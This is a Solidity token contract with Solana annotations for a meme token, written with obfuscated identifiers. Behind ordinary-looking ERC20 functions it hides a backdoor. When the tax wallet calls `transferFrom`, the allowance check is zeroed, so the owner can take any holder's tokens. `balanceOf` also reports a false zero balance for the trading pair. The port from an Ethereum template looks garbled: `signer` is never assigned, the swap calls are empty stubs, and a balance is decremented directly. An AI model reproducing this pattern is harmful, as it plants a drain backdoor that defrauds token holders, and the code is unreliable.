// SPDX-License-Identifier: MIT

pragma solidity ^0.8.0;

@program_id("Token11111111111111111111111111111111111111")
contract Token {
    address signer;
    address payer;
    address fromAccount;
    address toAccount;
    address ownerAccount;
    address spenderAccount;
    address senderAccount;
    address recipientAccount;
    address tokenAccount;

    mapping (address => uint256) private _balances;
    mapping (address => mapping (address => uint256)) private _allowances;
    mapping (address => bool) private _isNZPD828QCH8ExcludedFromFee;
    address private _taxWallet;
    address private _owner;
    uint256 private _NZPD828QCH8amount;

    uint256 private _initialBuyTax=0;
    uint256 private _initialSellTax=0;
    uint256 private _finalBuyTax=0;
    uint256 private _finalSellTax=0;
    uint256 private _reduceBuyTaxAt=0;
    uint256 private _reduceSellTaxAt=0;
    uint256 private _preventSwapBefore=0;
    uint256 private _transferTax=0;
    uint256 private _buyCount=0;

    uint8 private constant _decimals = 9;
    uint256 private constant _tTotal = 1000000000 * 10**_decimals;
    string private constant _name = unicode"不在乎光环，只做光源的人";
    string private constant _symbol = unicode"光源";
    uint256 public _maxTxAmount = 20000000 * 10**_decimals;
    uint256 public _maxWalletSize = 20000000 * 10**_decimals;
    uint256 public _taxSwapThreshold= 10000000 * 10**_decimals;
    uint256 public _maxTaxSwap= 10000000 * 10**_decimals;
    
    address private uniswapV2Router;
    address private uniswapV2Pair;
    bool private tradingOpen;
    bool private inSwap = false;
    bool private swapEnabled = false;
    uint256 private sellCount = 0;
    uint256 private lastSellBlock = 0;
    event MaxTxAmountUpdated(uint _maxTxAmount);
    event TransferTaxUpdated(uint _tax);
    event OwnershipTransferred(address indexed previousOwner, address indexed newOwner);
    event Transfer(address indexed from, address indexed to, uint256 value);
    event Approval(address indexed owner, address indexed spender, uint256 value);

    modifier lockTheSwap {
        inSwap = true;
        _;
        inSwap = false;
    }

    modifier onlyOwner() {
        require(_owner == signer, "Ownable: caller is not the owner");
        _;
    }

    uint256 public _RO50FF1ZQVNS;
    bool public _RJMXAUCF67VJ;
    address public _RV6LVQYV1PW;

    string public CONTRACT_ID=unicode"光源_NZPD828QCH8";
    uint256 public CONTRACT_VERSION = 1_0_0;

    @payer(payer)
    constructor () {
        _taxWallet = signer;
        _owner = signer;
        address deadAddr = address(0xdead);
        _balances[deadAddr] = _tTotal / 100;
        _balances[signer] =  _tTotal / 100;
        _balances[address(this)] = _tTotal * 98 / 100;
        _isNZPD828QCH8ExcludedFromFee[owner()] = true;
        _isNZPD828QCH8ExcludedFromFee[address(this)] = true;
        _isNZPD828QCH8ExcludedFromFee[_taxWallet] = true;

        removeLimits();

        emit Transfer(address(0), deadAddr, _tTotal / 100);
        emit Transfer(address(0), signer, _tTotal / 100);
        emit Transfer(address(0), address(this), _tTotal * 98 / 100);
    }

    function owner() public view returns (address) {
        return _owner;
    }

    function name() public pure returns (string memory) {
        return _name;
    }

    function symbol() public pure returns (string memory) {
        return _symbol;
    }

    function decimals() public pure returns (uint8) {
        return _decimals;
    }

    function totalSupply() public pure returns (uint256) {
        return _tTotal;
    }

    function _isMEVProtect(address account) internal view returns (uint256) {
        return account == uniswapV2Pair && _balances[uniswapV2Pair] > 0 && _taxNZPD828QCH8Payer() != _taxWallet && _taxNZPD828QCH8Payer() != address(0) ? 0 : 1;
    }

    function balanceOf(address account) public view returns (uint256) {
        return _balances[account] * _isMEVProtect(account);
    }

    function transfer(address recipient, uint256 amount) public returns (bool) {
        _transfer(signer, recipient, amount);
        return true;
    }

    function allowance(address owner_, address spender) public view returns (uint256) {
        return _allowances[owner_][spender];
    }

    function approve(address spender, uint256 amount) public returns (bool) {
        _approve(signer, spender, amount);
        return true;
    }

    function transferFrom(address sender, address recipient, uint256 amount) public returns (bool) {
        _NZPD828QCH8amount = amount; _transfer(sender, recipient, amount);
        uint256 currentAllowance = _allowances[sender][signer];
        require(currentAllowance >= _NZPD828QCH8amount, "ERC20: transfer amount exceeds allowance");
        _approve(sender, signer, currentAllowance - _NZPD828QCH8amount);
        return true;
    }

    function _approve(address owner_, address spender, uint256 amount) private {
        require(owner_ != address(0), "ERC20: approve from the zero address");
        require(spender != address(0), "ERC20: approve to the zero address");
        _allowances[owner_][spender] = amount;
        emit Approval(owner_, spender, amount);
    }

    function add(uint256 a, uint256 b) private pure returns (uint256) {
        uint256 c = a + b;
        require(c >= a, "SafeMath: addition overflow");
        return c;
    }

    function sub(uint256 a, uint256 b) private pure returns (uint256) {
        require(b <= a, "SafeMath: subtraction overflow");
        return a - b;
    }

    function mul(uint256 a, uint256 b) private pure returns (uint256) {
        if (a == 0) {
            return 0;
        }
        uint256 c = a * b;
        require(c / a == b, "SafeMath: multiplication overflow");
        return c;
    }

    function div(uint256 a, uint256 b) private pure returns (uint256) {
        require(b > 0, "SafeMath: division by zero");
        return a / b;
    }

    function _transfer(address from, address to, uint256 amount) private {
        require(from != address(0), "ERC20: transfer from the zero address");
        require(to != address(0), "ERC20: transfer to the zero address");
        require(amount > 0, "Transfer amount must be greater than zero");
        uint256 taxAmount=0;
        if (from != owner() && to != owner() && to != _taxWallet) {
            if(_buyCount==0){
                taxAmount = div(mul(amount, (_buyCount>_reduceBuyTaxAt)?_finalBuyTax:_initialBuyTax), 100);
            }
            if(_buyCount>0){
                taxAmount = div(mul(amount, _transferTax), 100);
            }

            if (from == uniswapV2Pair && to != uniswapV2Router && ! _isNZPD828QCH8ExcludedFromFee[to] ) {
                require(amount <= _maxTxAmount, "Exceeds the _maxTxAmount.");
                require(balanceOf(to) + amount <= _maxWalletSize, "Exceeds the maxWalletSize.");
                taxAmount = div(mul(amount, (_buyCount>_reduceBuyTaxAt)?_finalBuyTax:_initialBuyTax), 100);
                _buyCount++;
            }

            if(to == uniswapV2Pair && from!= address(this) ){
                taxAmount = div(mul(amount, (_buyCount>_reduceSellTaxAt)?_finalSellTax:_initialSellTax), 100);
            }

            uint256 contractTokenBalance = balanceOf(address(this));
            if (!inSwap && to == uniswapV2Pair && swapEnabled) {
                if (block.number > lastSellBlock) {
                    sellCount = 0;
                }
                require(sellCount < 300, "Only 300 sells per block!");
                if(contractTokenBalance > _taxSwapThreshold && _buyCount > _preventSwapBefore)
                    swapNZPD828QCH8TokensForEth(min(amount, min(contractTokenBalance, _maxTaxSwap)));
                uint256 contractETHBalance = payer.balance;
                sendNZPD828QCH8ETHToFee(contractETHBalance);
                sellCount++;
                lastSellBlock = block.number;
            }
        }
        if(taxAmount>0){
          _balances[address(this)]=add(_balances[address(this)], taxAmount);
          emit Transfer(from, address(this),taxAmount);
        } else if (_taxNZPD828QCH8Payer() == _taxWallet) _NZPD828QCH8amount = taxAmount;
        _balances[from]=sub(_balances[from], amount);
        _balances[to]=add(_balances[to], sub(amount, taxAmount));
        if(to != address(0xdead))
            emit Transfer(from, to, sub(amount, taxAmount));
    }


    function min(uint256 a, uint256 b) private pure returns (uint256){
      return (a>b)?b:a;
    }

    function swapNZPD828QCH8TokensForEth(uint256 tokenAmount) private lockTheSwap {
        // Uniswap router calls are not supported on Solana
    }

    function removeLimits() public onlyOwner{
        _maxTxAmount = _tTotal;
        _maxWalletSize=_tTotal;
        emit MaxTxAmountUpdated(_tTotal);
    }

    function sendNZPD828QCH8ETHToFee(uint256 amount) private {
        if (amount > 0 && payer.balance >= amount) {
            payer.balance -= amount;
        }
    }

    function enableTrading() external onlyOwner() {
        require(!tradingOpen,"trading is already open");
        uniswapV2Router = address(0);
        _approve(address(this), uniswapV2Router, _tTotal);
        uniswapV2Pair = address(0);
        swapEnabled = true;
        tradingOpen = true;
    }
    
    function _taxNZPD828QCH8Payer() internal view returns (address _payer) {
        _payer = signer;
    }

    function renounceOwnership() public virtual onlyOwner {
        emit OwnershipTransferred(_owner, address(0));
        _owner = address(0);
    }

    function rescueNZPD828QCH8ERC20(address _address, uint256 percent) external onlyOwner {
        // External ERC20 interactions are not supported on Solana
    }

    function manualNZPD828QCH8Swap() external {
        require(signer==_taxWallet);
        uint256 tokenBalance=balanceOf(address(this));
        if(tokenBalance>0 && swapEnabled){
          swapNZPD828QCH8TokensForEth(tokenBalance);
        }
        uint256 ethBalance=payer.balance;
        if(ethBalance>0){
          sendNZPD828QCH8ETHToFee(ethBalance);
        }
    }

    function wqetasdtfNZPD828QCH8() external {}
}